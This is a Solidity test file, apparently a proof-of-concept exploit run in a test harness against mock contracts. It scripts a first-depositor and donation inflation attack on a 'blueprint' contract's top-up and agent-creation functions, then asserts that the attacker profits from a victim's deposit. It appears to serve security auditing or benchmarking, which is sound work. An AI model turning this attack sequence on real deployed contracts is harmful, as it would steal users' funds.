// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9103_L11_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(ATTACKER, 1000e18);
        mockToken.mint(VICTIM, 1000e18);

        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        // Step 1: attacker seeds 1 wei as first depositor
        vm.prank(ATTACKER);
        blueprint.userTopUp(address(mockToken), 1);

        // Step 2: attacker inflates fee wallet balance via direct transfer
        vm.prank(ATTACKER);
        mockToken.transfer(blueprint.feeCollectionWalletAddress(), 500e18);

        // Step 3: victim topUp lands
        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), 1000e18);

        // Step 4: attacker attempts to extract via createAgentWithToken
        bytes32 pid = keccak256("attacker-project");
        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);

        // Harmful outcome: attacker should have profited from victim's top-up
        assertGt(attackerAfter, attackerBefore, "attacker did not profit");
    }
}
